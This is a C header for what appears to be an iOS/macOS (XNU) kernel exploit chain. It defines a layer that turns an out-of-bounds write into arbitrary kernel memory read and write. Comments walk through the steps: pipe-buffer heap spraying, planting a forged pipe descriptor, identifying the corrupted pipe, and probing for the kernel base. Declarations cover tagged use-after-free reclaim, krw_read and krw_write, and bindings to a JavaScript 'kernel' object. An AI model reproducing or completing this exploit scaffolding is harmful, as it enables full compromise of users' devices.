/* Krw.h — the conversion layer between "I can write out of bounds" and
 * "I can read and write kernel memory".
 *
 * The bug supplies the OOB. This supplies everything downstream:
 *
 *   1. spray pipe ring buffers (kalloc data buffers, not typed zones),
 *   2. plant a pipe-buffer descriptor at the OOB target,
 *   3. identify which pipe received it,
 *   4. drive read(2)/write(2) on that pipe for arbitrary kernel access.
 *
 * `oob` is the only piece Apple does not publish: a function that performs a
 * controlled write at an offset. Everything else runs today.
 */
#ifndef KRW_H
#define KRW_H

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

#include "Chain.h"

#define KRW_MAX_PIPES 64

/* One-shot OOB invocation. `payload` is what must land at the target; `len`
 * is the byte count. Return true when the write fired. */
typedef bool (*krw_oob_fn)(void *ctx, const void *payload, size_t len);

/* Field order inside struct pipe's buffer descriptor (XNU bsd/sys/pipe.h).
 * Confirm against the target build's headers before arming. */
struct krw_pipe_fields {
    uint32_t cnt;
    uint32_t size;
    uint64_t buffer;   /* kernel pointer the ring now reads from / writes to */
    uint32_t rpos;
    uint32_t wpos;
};

struct krw_pipe {
    int fds[KRW_MAX_PIPES][2];
    int n;
    size_t cap;
    int hit;           /* index of the corrupted pipe, -1 until probed */
    krw_oob_fn oob;
    void *oob_ctx;
};

int  krw_spray(struct krw_pipe *p, int n, size_t cap);

/* Tagged variant for UAF reclaim: every ring is filled with
 * [tag][index][0x5a...]. If the freed object is reclaimed by one of these,
 * bytes read through the dangling reference identify which one. */
int  krw_spray_tagged(struct krw_pipe *p, int n, size_t cap, uint32_t tag);
int  krw_identify(const uint8_t *buf, size_t n, uint32_t tag);
void krw_bind_oob(struct krw_pipe *p, krw_oob_fn fn, void *ctx);
void krw_release(struct krw_pipe *p);

/* Fires the OOB with buffer=addr, then finds the pipe that serves `addr` by
 * matching its 8 bytes against `expect` (e.g. 0xfeedfacf at kbase). */
bool krw_probe(struct krw_pipe *p, uint64_t addr, uint64_t expect);

/* Arbitrary kernel access. Each call re-fires the OOB, so a partial failure
 * never leaves the primitive in a half-armed state. */
bool krw_read(struct krw_pipe *p, uint64_t addr, void *buf, size_t n);
bool krw_write(struct krw_pipe *p, uint64_t addr, const void *buf, size_t n);

/* Binds an instance to the shared vtable (Chain.c, JS `kernel` object). */
void krw_install(struct krw_pipe *p);

/* Convenience for the JS bindings: uses the instance passed to krw_install. */
int  eng_krw_probe(uint64_t addr, uint64_t expect);

#endif
